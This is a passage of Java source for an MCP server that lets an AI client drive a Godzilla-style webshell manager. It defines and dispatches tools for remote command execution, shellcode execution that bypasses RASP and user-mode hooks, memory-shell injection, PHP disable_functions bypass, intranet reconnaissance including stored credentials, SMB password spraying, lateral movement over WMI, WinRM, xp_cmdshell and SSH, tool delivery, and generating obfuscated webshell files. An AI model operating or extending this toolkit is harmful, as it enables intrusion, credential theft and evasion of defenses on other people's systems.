        sb.append(",").append(t("shell_add","\u6dfb\u52a0\u65b0 WebShell(\u4ec5\u4fdd\u5b58\u914d\u7f6e,\u4e0d\u751f\u6210\u6587\u4ef6,\u4e0d\u8fde\u63a5)", p("url",s("\u5fc5\u586b"),"password",s("\u5fc5\u586b"),"secretKey",s("\u5fc5\u586b"),"payload",s("\u5fc5\u586b"),"cryption",s("\u5fc5\u586b"),"encoding",s("\u9ed8\u8ba4UTF-8"),"remark",s(""),"headers",s(""),"proxyType",s(""),"proxyHost",s(""),"proxyPort",s(""),"connTimeout",i(),"readTimeout",i())));
        sb.append(",").append(t("shell_edit","\u7f16\u8f91 Shell \u914d\u7f6e", p("shellId",s("\u5fc5\u586b"),"url",s(""),"password",s(""),"secretKey",s(""),"payload",s(""),"cryption",s(""),"encoding",s("UTF-8/GBK\u7b49"),"remark",s(""),"headers",s(""),"proxyType",s(""),"proxyHost",s(""),"connTimeout",i(),"readTimeout",i(),"c2Profile",s(""))));
        sb.append(",").append(t("shell_delete","\u5220\u9664 Shell", p("shellId",s("\u5fc5\u586b"))));
        // System (2)
        sb.append(",").append(t("shell_info","\u83b7\u53d6\u8fdc\u7a0b\u7cfb\u7edf\u4fe1\u606f(DB encoding\u81ea\u52a8\u5e26\u5165;\u7a7a\u5219\u81ea\u68c0)", p("shellId",s("\u5fc5\u586b"),"encoding",s("\u53ef\u9009:GBK/UTF-8/\u6216auto"))));
        sb.append(",").append(t("shell_test","\u6d4b\u8bd5 Shell \u8fde\u63a5(DB encoding\u81ea\u52a8\u5e26\u5165)", p("shellId",s("\u5fc5\u586b"),"encoding",s("\u53ef\u9009:GBK/UTF-8/auto"))));
        sb.append(",").append(t("shell_detect_encoding","\u81ea\u52a8\u68c0\u6d4b\u8fdc\u7a0b\u63a7\u5236\u53f0\u7f16\u7801(chcp/locale)\u5e76\u5199\u56deDB", p("shellId",s("\u5fc5\u586b"),"persist",s("\u9ed8\u8ba4true,\u4f20false\u53ea\u68c0\u4e0d\u5199"))));
        // Command (1)
        sb.append(",").append(t("shell_exec","\u6267\u884c\u7cfb\u7edf\u547d\u4ee4", p("shellId",s("\u5fc5\u586b"),"command",s("\u5fc5\u586b"),"encoding",s("\u53ef\u9009:GBK/UTF-8/\u6216auto"),"os",s("\u53ef\u9009 win/linux"))));
        sb.append(",").append(t("shell_exec_jvm","JVM \u5c42\u547d\u4ee4\u6267\u884c(Java \u8f7d\u8377): \u7ed5\u8fc7 Runtime.exec/ProcessBuilder/ProcessImpl.start/\u6784\u9020\u5668\u7b49\u5168\u90e8 Java \u5c42 RASP Hook, \u76f4\u8fbe native create/forkAndExec; JDK 6-17 \u81ea\u9002\u5e94(\u542b 16+ \u5f3a\u5c01\u88c5\u7ed5\u8fc7); \u5b50\u8fdb\u7a0b\u4ecd\u4e3a cmd/sh", p("shellId",s("\u5fc5\u586b"),"command",s("\u5fc5\u586b"),"mode",s("\u53ef\u9009 auto|unsafe|reflect|pb, \u9ed8\u8ba4 auto (unsafe \u4f18\u5148\u9010\u7ea7\u964d\u7ea7)"))));
        sb.append(",").append(t("jvm_shellcode","JVM \u5c42 x64 shellcode \u6267\u884c(Java \u8f7d\u8377): \u76ee\u6807\u7aef\u76f4\u63a5 syscall \u5206\u914d RWX \u5e76\u5728 java.exe \u8fdb\u7a0b\u5185\u8df3\u8f6c\u6267\u884c, \u96f6 DLL/JNA/JNI/\u5b50\u8fdb\u7a0b, \u4e0d\u8c03 kernel32/ntdll \u5bfc\u51fa(\u7ed5\u7528\u6237\u6001 ntdll hook); JDK 6-17 \u81ea\u9002\u5e94; \u56de\u663e: \u8fd4\u56de returned=<rax> + \u6355\u83b7\u7684 stdout/stderr(\u5185\u5b58 EXE/Donut \u6a21\u5757\u6253\u5370\u7684\u5185\u5bb9, \u9ed8\u8ba4\u5f00\u542f, 4MB \u4e0a\u9650) + shellcode \u5199\u5165 rdx \u7f13\u51b2\u533a{cap,len,data} \u7684\u5185\u5bb9", p("shellId",s("\u5fc5\u586b"),"shellcode",s("\u4e8c\u9009\u4e00, hex \u6587\u672c: 48 c7 c0 37 13 00 00 c3 / 0x48,0xc7 / 48c7c037"),"cmd",s("\u4e8c\u9009\u4e00, \u5185\u7f6e\u96f6\u5b50\u8fdb\u7a0b\u547d\u4ee4: whoami | dir [path] | type <file> | ps | env"),"arg",s("cmd \u7684\u53c2\u6570(dir \u8def\u5f84 / type \u6587\u4ef6)"),"base64",s("\u53ef\u9009 1=shellcode \u4e3a base64 \u539f\u59cb\u5b57\u8282(\u5982 Donut \u8f93\u51fa)"),"capture",s("\u53ef\u9009 0=\u4e0d\u91cd\u5b9a\u5411 stdout/stderr"),"debug",s("\u53ef\u9009 1=\u8ffd\u52a0\u6b65\u9aa4\u65e5\u5fd7(\u504f\u79fb/Method*/\u8df3\u677f\u5730\u5740)"))));
        // File ops (12)
        sb.append(",").append(t("file_list","\u5217\u51fa\u76ee\u5f55(\u539f\u751fAPI,\u7ed3\u6784\u5316\u8f93\u51fa)", p("shellId",s("\u5fc5\u586b"),"path",s("\u9ed8\u8ba4\u5f53\u524d\u76ee\u5f55"),"encoding",s("\u53ef\u9009:GBK/UTF-8/auto"))));
        sb.append(",").append(t("file_read","\u8bfb\u53d6\u6587\u4ef6\u5185\u5bb9(\u9002\u5408\u5c0f\u6587\u4ef6/\u914d\u7f6e\u6587\u4ef6,>512KB\u81ea\u52a8\u63d0\u793a\u7528file_download_local)", p("shellId",s("\u5fc5\u586b"),"path",s("\u5fc5\u586b"),"encoding",s("\u53ef\u9009,\u9ed8\u8ba4\u7528Shell\u7f16\u7801"))));
        sb.append(",").append(t("file_upload_local","\u672c\u5730\u6587\u4ef6\u76f4\u4f20\u8fdc\u7a0b(\u670d\u52a1\u7aef\u8bfb\u6587\u4ef6,\u81ea\u52a8\u5206\u7247,\u4e0d\u7ecfAI)", p("shellId",s("\u5fc5\u586b"),"localPath",s("\u5fc5\u586b,\u672c\u5730\u8def\u5f84"),"remotePath",s("\u5fc5\u586b,\u8fdc\u7a0b\u8def\u5f84"))));
        sb.append(",").append(t("file_download_local","\u8fdc\u7a0b\u6587\u4ef6\u76f4\u63a5\u4fdd\u5b58\u5230\u672c\u5730(\u670d\u52a1\u7aef\u5199\u6587\u4ef6,\u4e0d\u7ecfAI)", p("shellId",s("\u5fc5\u586b"),"remotePath",s("\u5fc5\u586b,\u8fdc\u7a0b\u8def\u5f84"),"localPath",s("\u5fc5\u586b,\u672c\u5730\u4fdd\u5b58\u8def\u5f84"))));
        sb.append(",").append(t("file_delete","\u5220\u9664\u6587\u4ef6", p("shellId",s("\u5fc5\u586b"),"path",s("\u5fc5\u586b"))));
        sb.append(",").append(t("file_copy","\u590d\u5236\u6587\u4ef6", p("shellId",s("\u5fc5\u586b"),"src",s("\u5fc5\u586b"),"dest",s("\u5fc5\u586b"))));
        sb.append(",").append(t("file_move","\u79fb\u52a8/\u91cd\u547d\u540d\u6587\u4ef6", p("shellId",s("\u5fc5\u586b"),"src",s("\u5fc5\u586b"),"dest",s("\u5fc5\u586b"))));
        sb.append(",").append(t("file_mkdir","\u521b\u5efa\u76ee\u5f55", p("shellId",s("\u5fc5\u586b"),"path",s("\u5fc5\u586b"))));
        sb.append(",").append(t("file_attr","\u8bbe\u7f6e\u6587\u4ef6\u5c5e\u6027/\u65f6\u95f4", p("shellId",s("\u5fc5\u586b"),"path",s("\u5fc5\u586b"),"type",s("fileBasicAttr \u6216 fileTimeAttr"),"attr",s("\u5c5e\u6027\u503c"))));
        sb.append(",").append(t("file_remote_down","\u8fdc\u7a0b\u4e0b\u8f7d\u5230\u76ee\u6807", p("shellId",s("\u5fc5\u586b"),"url",s("\u5fc5\u586b"),"savePath",s("\u5fc5\u586b"))));
        sb.append(",").append(t("file_roots","\u5217\u51fa\u6587\u4ef6\u7cfb\u7edf\u6839\u76ee\u5f55", p("shellId",s("\u5fc5\u586b"))));
        // DB = \u754c\u9762\u300c\u6570\u636e\u5e93\u300d\u6807\u7b7e(\u8fde Shell \u540e\u7528\u5df2\u4fdd\u5b58\u7684 DatabaseConfig)
        sb.append(",").append(t("db_connect","\u7ecf WebShell \u8fde\u5185\u7f51\u5e93(\u754c\u9762\u300c\u6570\u636e\u5e93\u300d). \u7528\u6237\u8bf4\u300c\u8fde\u63a5 127.0.0.1 1433 sa 123456 sqlserver\u300d\u65f6: target\u586b\u8fd9\u4e00\u4e32, \u6216\u5206\u5f00\u4f20 host/port/user/pass/type", p("shellId",s("\u5fc5\u586b"),"target",s("\u4f8b: 127.0.0.1 1433 sa 123456 sqlserver"),"dbHost",s("\u4f8b 127.0.0.1"),"dbPort",s("\u4f8b 1433"),"dbUser",s("\u4f8b sa"),"dbPass",s(""),"dbType",s("sqlserver/mysql/oracle/postgresql/sqlite"),"dbName",s("\u53ef\u9009,\u9ed8\u8ba4 master/mysql/postgres"),"configName",s("\u53ef\u9009,\u4fdd\u5b58\u540d"))));
        sb.append(",").append(t("db_exec","\u8d70\u754c\u9762\u6570\u636e\u5e93\u9762\u677f\u7684 execSql\u3002\u5148 db_connect \u6216\u76f4\u63a5\u7528\u5df2\u4fdd\u5b58\u8fde\u63a5", p("shellId",s("\u5fc5\u586b"),"sql",s("\u5fc5\u586b"),"configName",s("\u53ef\u9009"),"dbName",s("\u5f53\u524d\u5e93,\u53ef\u9009"),"execType",s("select/update,\u53ef\u7701\u7565"))));
        sb.append(",").append(t("db_databases","\u5217\u5e93(\u540c\u754c\u9762\u5de6\u4fa7\u6811\u5237\u65b0)", p("shellId",s("\u5fc5\u586b"),"configName",s("\u53ef\u9009"))));
        sb.append(",").append(t("db_tables","\u5217\u8868", p("shellId",s("\u5fc5\u586b"),"database",s("\u5fc5\u586b,\u5e93\u540d"),"configName",s("\u53ef\u9009"))));
        sb.append(",").append(t("db_preview","\u9884\u89c8\u8868(\u524d10\u884c)", p("shellId",s("\u5fc5\u586b"),"table",s("\u5fc5\u586b"),"database",s("\u5e93\u540d"),"configName",s("\u53ef\u9009"))));
        sb.append(",").append(t("db_count","\u8868\u884c\u6570", p("shellId",s("\u5fc5\u586b"),"table",s("\u5fc5\u586b"),"database",s("\u5e93\u540d"),"configName",s("\u53ef\u9009"))));
        sb.append(",").append(t("db_list_types","\u5f53\u524d Payload \u652f\u6301\u7684\u5e93\u7c7b\u578b", p("shellId",s("\u5fc5\u586b"))));
        sb.append(",").append(t("db_configs","\u67e5\u770b/\u7ba1\u7406\u754c\u9762\u5df2\u4fdd\u5b58\u7684\u6570\u636e\u5e93\u8fde\u63a5", p("shellId",s("\u5fc5\u586b"),"action",s("list/add/get/update/delete"),"configName",s(""),"dbType",s(""),"dbHost",s(""),"dbPort",s(""),"dbName",s(""),"dbUser",s(""),"dbPass",s(""),"dbCharset",s(""),"dbInfo",s("\u53ef\u9009 YAML"))));
        // Payloads (1)
        sb.append(",").append(t("payload_list","\u5217\u51fa\u6240\u6709 Payload \u53ca\u53ef\u7528\u52a0\u5bc6\u5668(Cryption)\u3002\u975eC2\u52a0\u5bc6\u5668\u76f4\u63a5\u7528\u4e8eshell_create;C2\u52a0\u5bc6\u5668(\u540d\u542bC2)\u8fd8\u9700c2profile_list\u67e5\u6a21\u677f", p()));
        // C2 Profile (2)
        sb.append(",").append(t("c2profile_list","\u5217\u51fa\u53ef\u7528\u7684 C2 \u914d\u7f6e\u6a21\u677f(\u7528\u4e8e JAVA_C2 \u7b49C2\u52a0\u5bc6\u5668\u751f\u6210Shell\u65f6\u9009\u6a21\u677f)", p("payload",s("\u53ef\u9009\u8fc7\u6ee4"))));
        sb.append(",").append(t("c2profile_get","\u83b7\u53d6\u6307\u5b9a C2 \u914d\u7f6e\u6a21\u677f\u7684\u5b8c\u6574\u5185\u5bb9", p("name",s("\u5fc5\u586b,\u4ece c2profile_list \u83b7\u53d6\u6a21\u677f\u540d"))));
        // Env (1)
        sb.append(",").append(t("shell_env","\u8bfb\u53d6/\u8bbe\u7f6e Shell \u73af\u5883\u53d8\u91cf", p("shellId",s("\u5fc5\u586b"),"action",s("get/set/del/list"),"key",s(""),"value",s(""))));
        // Export/Import (2)
        sb.append(",").append(t("shell_export","\u5bfc\u51fa Shell \u914d\u7f6e\u4e3a\u94fe\u63a5", p("shellId",s("\u53ef\u9009\u5355\u4e2a\u6216\u591a\u4e2a"))));
        sb.append(",").append(t("shell_import","\u4ece gsl5://import?data=... \u94fe\u63a5\u5bfc\u5165 Shell\uff08\u81ea\u52a8\u56de\u8fde\u6d4b\u8bd5\uff0c\u8fd4\u56de\u8fde\u63a5\u72b6\u6001\u548c\u7cfb\u7edf\u4fe1\u606f\uff09", p("link",s("\u5fc5\u586b,gsl5://..."))));
        // Settings (2)
        sb.append(",").append(t("settings_get","\u8bfb\u53d6\u5e94\u7528\u8bbe\u7f6e", p("key",s("\u53ef\u9009"))));
        sb.append(",").append(t("settings_set","\u4fee\u6539\u5e94\u7528\u8bbe\u7f6e", p("key",s("\u5fc5\u586b"),"value",s("\u5fc5\u586b"))));
                sb.append(",").append(t("config_read","\u8bfb\u53d6 config.yaml", p()));
        sb.append(",").append(t("config_write","\u5199\u5165 config.yaml", p("content",s("\u5185\u5bb9"))));
        // ==== plugin driver / presets + async tasks (2026-11-26) ====
        sb.append(",").append(t("plugin_invoke","通用插件驱动: 反射实例化任意插件, 设置输入字段, 点击按钮, 收集结果文本 (覆盖未做MCP封装的所有插件)", p("shellId",s("必填"),"plugin",s("必填, 插件注解名或类简名, 如 MemoryShellInject/PortScan/BypassDisableFunctions"),"fields",s("可选, {字段名:值} 写入 JTextField/JTextArea/JComboBox/JCheckBox"),"action",s("可选, 按钮方法名如 injectButtonClick; 缺省自动取第一个 *ButtonClick"),"waitMs",s("可选, 等结果稳定超时毫秒, 默认30000"))));
        sb.append(",").append(t("plugin_evalcode","目标端执行代码: Java(客户端编译后下发)/PHP(原生eval), 走 EvalCode 插件通道", p("shellId",s("必填"),"code",s("必填, 代码内容"))));
        sb.append(",").append(t("plugin_execassembly","C#/NetCore 内存加载执行本地 .NET 程序集 (InlineExecuteAssembly, 不落地)", p("shellId",s("必填"),"localPath",s("必填, 操作机上程序集路径"),"args",s("可选, 命令行参数"))));
        sb.append(",").append(t("plugin_portscan","目标侧端口扫描 (走 PortScan 插件; 大范围建议用 mcp_task_start 异步)", p("shellId",s("必填"),"host",s("必填"),"ports",s("必填, 如 80,443,3306-3389"),"onlyOpen",s("可选, 默认true"))));
        sb.append(",").append(t("plugin_enumdbconn","枚举目标端应用已配置的数据库连接 (ShellDriver, Java载荷)", p("shellId",s("必填"))));
        sb.append(",").append(t("plugin_memshell_inject","向目标容器注入 Godzilla 内存马 (会污染容器影响后续测试, 谨慎使用)", p("shellId",s("必填"),"pass",s("必填"),"key",s("必填"))));
        sb.append(",").append(t("plugin_bypass_df","PHP disable_functions 绕过 (mem=LD_PRELOAD/env=putenv/fpm=FastCGI/amc=mod_cgi)", p("shellId",s("必填"),"mode",s("必填, mem|env|fpm|amc"),"command",s("必填, 要执行的命令"),"tempPath",s("可选, 临时目录"))));
        // ==== intranet pivot toolkit (via shell command execution, 2026-11-26) ====
        sb.append(",").append(t("net_recon","内网情报采集(经当前shell执行): ipconfig/route/arp/域信息/本机管理员/共享/已存凭据(cmdkey)/RDP最近连接/防火墙/杀软, 输出结构化 YAML + candidate_ips 与下一步建议", p("shellId",s("必填"))));
        sb.append(",").append(t("net_scan","从shell所在主机发起内网扫描(流量不出网): TCP端口/存活, 输出 alive + 按主机分组的 open 端口 + 服务名; 大网段请用 mcp_task_start", p("shellId",s("必填"),"hosts",s("必填, ip列表或 CIDR, 如 10.0.0.0/24 或 10.0.0.1,10.0.0.2"),"ports",s("可选, 默认 22,80,135,139,443,445,1433,3306,3389,5432,6379,8080,9200"),"mode",s("可选, tcp|alive, 默认 tcp"))));
        sb.append(",").append(t("pivot_exec","从当前shell横向到内网其他主机执行命令: smb(WMI Win32_Process.Create)|winrm(NTLM)|atexec(计划任务)|mssql(xp_cmdshell)|redis|ssh, 统一入参/输出", p("shellId",s("必填"),"proto",s("必填, smb|winrm|atexec|mssql|redis|ssh"),"host",s("必填, 目标内网IP"),"cmd",s("必填, 要执行的命令"),"user",s("可选, 默认 administrator/root"),"pass",s("可选"),"domain",s("可选, Windows 域名"),"port",s("可选, 按协议默认"))));
        sb.append(",").append(t("cred_spray","口令喷洒(经shell, SMB IPC$ 认证探测, 锁定感知): 多主机×多用户×多口令, 返回有效凭据对", p("shellId",s("必填"),"hosts",s("必填, 逗号分隔"),"users",s("必填, 逗号分隔"),"passwords",s("必填, 逗号分隔"),"domain",s("可选"),"delayMs",s("可选, 每次尝试间隔, 默认300"))));
        sb.append(",").append(t("pivot_tool","把操作机上的工具(exe/脚本/fscan)经当前shell投递到目标主机, 返回运行命令模板", p("shellId",s("必填"),"localPath",s("必填, 本地文件"),"remoteDir",s("可选, 默认 C:\\Windows\\Temp 或 /tmp"),"run",s("可选, 自定义运行模板, {file}=远端路径"))));
        sb.append(",").append(t("mcp_task_start","Async task: run a tool in the background and return taskId immediately", p("tool",s("\u5fc5\u586b, tool name"),"args",s("\u53ef\u9009, arguments object"),"timeoutMs",i())));
        sb.append(",").append(t("mcp_task_poll","Poll async task status and incremental output", p("taskId",s("\u5fc5\u586b"),"offset",i(),"limit",i())));
        sb.append(",").append(t("mcp_task_list","List all async tasks", p()));
        sb.append(",").append(t("mcp_task_cancel","Cancel a running or queued async task", p("taskId",s("\u5fc5\u586b"),"reason",s("\u53ef\u9009"))));
        sb.append(",").append(t("mcp_output_page","Fetch the next page of a paginated tool output by cursor", p("cursor",s("\u5fc5\u586b, nextCursor from previous response"),"offset",i(),"limit",i())));
        sb.append(",").append(t("mcp_config","\u751f\u6210/\u5199\u5165 Claude \u6216 Codex \u7684 MCP \u914d\u7f6e", p("client",s("\u53ef\u9009:claude|codex|all,\u9ed8\u8ba4claude"),"transport",s("\u53ef\u9009:http|sse,\u9ed8\u8ba4http"),"outputPath",s("\u53ef\u9009,\u5199\u51fa\u6587\u4ef6\u8def\u5f84"),"host",s("\u53ef\u9009,\u7f51\u5361IP/\u57df\u540d,auto=\u81ea\u52a8"),"write",s("\u53ef\u9009:true=\u5199\u5165\u672c\u673a\u9ed8\u8ba4\u8def\u5f84"))));
        sb.append(",").append(t("mcp_status","MCP \u670d\u52a1\u72b6\u6001(\u542b\u7ed1\u5b9a\u5730\u5740/\u53ef\u8bbf\u95eeURL)", p()));
        sb.append(",").append(t("oplog_query","\u67e5\u8be2\u56e2\u961f\u64cd\u4f5c\u65e5\u5fd7", p("limit",i(),"action",s("\u53ef\u9009"))));
        sb.append(",").append(t("shell_backup","\u5907\u4efd Shell \u5217\u8868", p("genFile",s("\u53ef\u9009"))));
        sb.append(",").append(t("shell_count","Shell \u7edf\u8ba1", p("group",s("\u53ef\u9009"))));
        sb.append(",").append(t("shell_search","\u641c\u7d22 Shell", p("keyword",s("\u5173\u952e\u8bcd"))));
        sb.append(",").append(t("shell_clone","\u514b\u9686 Shell", p("shellId",s("\u5fc5\u586b"),"newUrl",s("\u53ef\u9009"))));
        sb.append(",").append(t("shell_batch_test","\u6279\u91cf\u6d4b\u8bd5\u8fde\u63a5", p("group",s("\u53ef\u9009"))));
        sb.append(",").append(t("shell_create","\u76f4\u63a5\u751f\u6210WebShell\u6587\u4ef6\u3002\u652f\u6301\u6a21\u7cca\u52a0\u5bc6\u5668\u540d(aesbase64/java_c2/gzip\u7b49\u81ea\u52a8\u8bc6\u522b),C2\u7c7b\u578b\u81ea\u52a8\u9009\u6a21\u677f,\u65e0\u9700payload_list/c2profile_list", p("url",s("\u9009\u586b"),"password",s("\u9009\u586b,\u9ed8\u8ba4pass"),"secretKey",s("\u9009\u586b,\u9ed8\u8ba4key"),"payload",s("\u9009\u586b,\u9ed8\u8ba4JavaDynamicPayload"),"cryption",s("\u5fc5\u586b,\u652f\u6301\u6a21\u7cca\u540d\u5982aesbase64/java_c2/gzip"),"genFile",s("\u5fc5\u586b,\u8f93\u51fa\u8def\u5f84"),"obfuscation",s("\u9009\u586b:none/default/superObfuscation/superUnicode/superHex/superXml/superRandom/superDouble"),"c2Profile",s("\u9009\u586b,C2\u7c7b\u578b\u81ea\u52a8\u9009\u7b2c\u4e00\u4e2a"))));
        sb.append(",").append(t("process_list","\u8fdb\u7a0b\u5217\u8868", p("shellId",s("\u5fc5\u586b"))));
        sb.append(",").append(t("file_search","\u641c\u7d22\u6587\u4ef6", p("shellId",s("\u5fc5\u586b"),"pattern",s("\u5fc5\u586b"),"path",s("\u53ef\u9009"))));
        sb.append(",").append(t("net_info","\u7f51\u7edc\u4fe1\u606f", p("shellId",s("\u5fc5\u586b"))));
        // Plugin tools (scanned @McpTool); dedupe by name - impl selected by shell payload at call time
        scanPluginTools();
        java.util.HashSet<String> seenTools = new java.util.HashSet<>();
        for (PluginToolInfo info : PLUGIN_TOOLS) {
            if (seenTools.add(info.name)) {
                sb.append(",").append(t(info.name, info.ann.desc(), pluginToolSchema(info)));
            }
        }
        sb.append("]}}");
        return sb.toString();
    }

    // ==================== TOOLS CALL DISPATCH ====================
    private McpToolDispatcher.ToolInvoker createToolInvoker() {
        return new McpToolDispatcher.ToolInvoker() {
            @Override
            public String getToolsListJson() {
                return toolsList(0);
            }

            @Override
            public String invokeBuiltinOrPlugin(String name, Map<String, Object> a) throws Exception {
                return executeToolByName(name, a);
            }
        };
    }

    private String toolsCall(String sessionId, Object params, Object id, McpObservability.RequestAudit audit) {
        return toolDispatcher.handleToolsCall(sessionId, params, id, audit, createToolInvoker());
    }

    /** Single dispatch point for every tool by name; also the entry used by async tasks. */
    private String executeToolByName(String name, Map<String, Object> a) throws Exception {
        if (!isToolEnabled(name)) {
            throw McpToolException.permissionDenied("Tool '" + name + "' is disabled by MCP manager");
        }
        String text;
        switch (name) {
                case "shell_count":  text = shellCount(a); break;
                case "shell_search": text = shellSearch(a); break;
                case "shell_list":   text = shellList(a); break;
                case "shell_get":    text = shellGet(a); break;
                case "shell_add":    text = shellAdd(a); break;
                case "shell_edit":   text = shellEdit(a); break;
                case "shell_delete": text = shellDelete(a); break;
                case "shell_clone":  text = shellClone(a); break;
                case "shell_batch_test": text = shellBatchTest(a); break;
                case "shell_info":   text = shellInfo(a); break;
                case "shell_test":   text = shellTest(a); break;
                case "shell_detect_encoding": text = shellDetectEncoding(a); break;
                case "shell_exec":   text = shellExec(a); break;
                case "shell_exec_jvm": text = shellExecJvm(a); break;
                case "jvm_shellcode": text = jvmShellcode(a); break;
                case "process_list": text = processList(a); break;
                case "file_search":  text = fileSearch(a); break;
                case "net_info":     text = netInfo(a); break;
                case "file_list":    text = fileList(a); break;
                case "file_read":    text = fileRead(a); break;
                case "file_upload_local": text = fileUploadLocal(a); break;
                case "file_download_local": text = fileDownloadLocal(a); break;
                case "file_delete":  text = fileDelete(a); break;
                case "file_copy":    text = fileCopy(a); break;
                case "file_move":    text = fileMove(a); break;
                case "file_mkdir":   text = fileMkdir(a); break;
                case "file_attr":    text = fileAttr(a); break;
                case "file_remote_down": text = fileRemoteDown(a); break;
                case "file_roots":   text = fileRoots(a); break;
                case "db_connect":   text = dbConnect(a); break;
                case "db_exec":      text = dbExec(a); break;
                case "db_databases": text = dbDatabases(a); break;
                case "db_tables":    text = dbTables(a); break;
                case "db_preview":   text = dbPreview(a); break;
                case "db_count":     text = dbCount(a); break;
                case "db_list_types": text = dbListTypes(a); break;
                case "db_configs":   text = dbConfigs(a); break;
                case "payload_list": text = payloadList(); break;
                case "c2profile_list": text = c2profileList(a); break;
                case "c2profile_get":  text = c2profileGet(a); break;
                case "shell_env":    text = shellEnv(a); break;
                case "shell_export": text = shellExport(a); break;
                case "shell_import": text = shellImport(a); break;
                case "shell_create":  text = shellCreate(a); break;
                case "settings_get": text = settingsGet(a); break;
                case "settings_set": text = settingsSet(a); break;
                case "config_read":  text = configRead(a); break;
                case "config_write": text = configWrite(a); break;
                case "oplog_query":  text = oplogQuery(a); break;
                case "shell_backup": text = shellBackup(a); break;
                case "mcp_status":  text = mcpStatus(a); break;
                case "mcp_config":  text = mcpConfig(a); break;
                // ==== generic plugin driver + curated plugin presets (2026-11-26) ====
                case "plugin_invoke": text = pluginInvoke(a); break;
                case "plugin_evalcode": text = pluginEvalCode(a); break;
                case "plugin_execassembly": text = pluginExecAssembly(a); break;
                case "plugin_portscan": text = pluginPortScan(a); break;
                case "plugin_enumdbconn": text = pluginEnumDbConn(a); break;
                case "plugin_memshell_inject": text = pluginMemShellInject(a); break;
                case "plugin_bypass_df": text = pluginBypassDf(a); break;
                // ==== intranet pivot toolkit (via shell command execution, 2026-11-26) ====
                case "net_recon":    text = netRecon(a); break;
                case "net_scan":     text = netScan(a); break;
                case "pivot_exec":   text = pivotExec(a); break;
                case "cred_spray":   text = credSpray(a); break;
                case "pivot_tool":   text = pivotTool(a); break;
                // ==== async task machinery ====
                case "mcp_task_start":
                case "mcp_task_poll":
                case "mcp_task_list":
                case "mcp_task_cancel":
                case "mcp_output_page":
                    throw McpToolException.unsupported("Control tool must be invoked through MCP tools/call dispatcher: " + name);
                default: {
                    return callPluginTool(name, a);
                }
            }
        return text;
    }

    // ==================== IMPLEMENTATIONS ====================

    private ShellEntity getShell(Map<String, Object> a) {
        String sid = (String) a.get("shellId");
        ShellEntity sh = Db.getOneShell(sid);
        if (sh == null) throw new RuntimeException("\u672a\u627e\u5230 Shell: " + sid);
        return sh;
    }

    private ShellEntity getShellInit(Map<String, Object> a) {
        String sid = (String) a.get("shellId");
        // encoding param: explicit charset, or "auto" to force re-detect
        String encParam = a.containsKey("encoding") ? String.valueOf(a.get("encoding")) : null;
        if (encParam != null && (encParam.isEmpty() || "null".equalsIgnoreCase(encParam))) encParam = null;
        boolean forceAuto = encParam != null && "auto".equalsIgnoreCase(encParam.trim());
        String encOverride = (encParam != null && !forceAuto) ? encParam.trim() : null;

        try {
            shellCache.lockShellInterruptibly(sid);
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
            throw McpToolException.cancelled("Interrupted while waiting for session lock: " + sid);
        }
        try {
            ShellEntity sh = shellCache.get(sid);
            if (sh != null && sh.getPayloadModule() != null) {
                boolean encOk = !forceAuto && (encOverride == null
                        || encOverride.equalsIgnoreCase(safeEncoding(sh.getEncoding())));
                if (encOk && probeCachedSession(sh)) {
                    return sh;
                }
                // 缓存里的 payload 带着上一次的 sessionId。目标端 w3wp 一回收，
                // 静态 sessionTable 就没了，payload 对非 test 请求直接 return 空响应，
                // 表现为所有工具「静默无输出」。这里每次取缓存都先 test 一下：
                // 正常时 test 会顺手刷新 sessionId，失败就丢掉缓存重新初始化。
                closeShell(sid);
            }
            sh = getShell(a);
            String dbEncoding = sh.getEncoding() == null ? "" : sh.getEncoding().trim();
            boolean dbEmpty = dbEncoding.isEmpty();
            if (encOverride != null) {
                sh.setEncoding(encOverride);
            } else {
                sh.setEncoding(safeEncoding(dbEncoding));
            }
            if (!sh.initShellOpertion()) {
                shellCache.invalidate(sid);
                throw McpToolException.ioError("Shell \u521d\u59cb\u5316\u5931\u8d25" + (sh.lastInitError != null ? ": " + sh.lastInitError : ""), null);
            }
            if (encOverride != null) {
                sh.setEncoding(safeEncoding(sh.getEncoding()));
            } else if (forceAuto || dbEmpty) {
                applyAutoEncoding(sh, dbEncoding, true);
            } else {
                verifyEncodingWithProbe(sh, dbEncoding);
            }
            shellCache.put(sid, sh);
            return sh;
        } finally {
            shellCache.unlockShell(sid);
        }
    }

    /**
     * \u6821\u9a8c\u7f13\u5b58 ShellEntity \u7684 payload \u4f1a\u8bdd\u662f\u5426\u8fd8\u6d3b\u7740\u3002
     * test() \u5728 CSharp/Java payload \u91cc\u90fd\u4f1a\u8fd4\u56de\u5e76\u5199\u5165\u65b0\u7684 sessionId\uff0c\u76f8\u5f53\u4e8e\u4e00\u6b21\u4f4e\u8c03\u7684\u5fc3\u8df3\uff1b
     * \u76ee\u6807\u7aef sessionTable \u4e22\u5931\uff08IIS \u56de\u6536/worker \u66f4\u6362\uff09\u65f6\u8fd4\u56de false\uff0c\u8c03\u7528\u65b9\u4f1a\u91cd\u5efa\u3002
     */
    private boolean probeCachedSession(ShellEntity sh) {
        try {
            Payload pl = sh.getPayloadModule();
            return pl != null && pl.test();
        } catch (Throwable t) {
            return false;
        }
    }

    /** \u8fd4\u56de\u975e\u7a7a encoding\uff0c\u7a7a/\u7a7a\u4e32/null \u56de\u9000 UTF-8 */
    private static String safeEncoding(String encoding) {
        if (encoding == null) return "UTF-8";
        String e = encoding.trim();
        return e.isEmpty() ? "UTF-8" : e;
    }

    /**
     * Cheap verify: one chcp/locale probe. If remote codepage clearly differs from DB,
     * switch + re-init + persist. Avoids multi-candidate scoring on every cold connect.
     */
    private void verifyEncodingWithProbe(ShellEntity sh, String dbEncoding) {
        try {
            Payload pl = sh.getPayloadModule();
            if (pl == null) { sh.setEncoding(safeEncoding(dbEncoding)); return; }
            String os = "";
            try { os = pl.getOsInfo(); } catch (Exception ignored) {}
            boolean isWin = os != null && os.toLowerCase().contains("win");
            String probe = isWin
                    ? pl.execCommand("chcp")
                    : pl.execCommand("locale charmap 2>/dev/null || echo $LANG");
            String fromProbe = parseEncodingFromProbe(probe, isWin);
            String cur = safeEncoding(dbEncoding);
            if ("Auto".equalsIgnoreCase(cur)) return; // Auto: Encoding.Decoding 逐响应自动探测，无需 chcp 改写
            if (fromProbe != null && !fromProbe.equalsIgnoreCase(cur)) {
                sh.setEncoding(fromProbe);
                try { if (sh.getPayloadModule() != null) sh.getPayloadModule().close(); } catch (Exception ignored) {}
                if (!sh.initShellOpertion()) {
                    sh.setEncoding(cur);
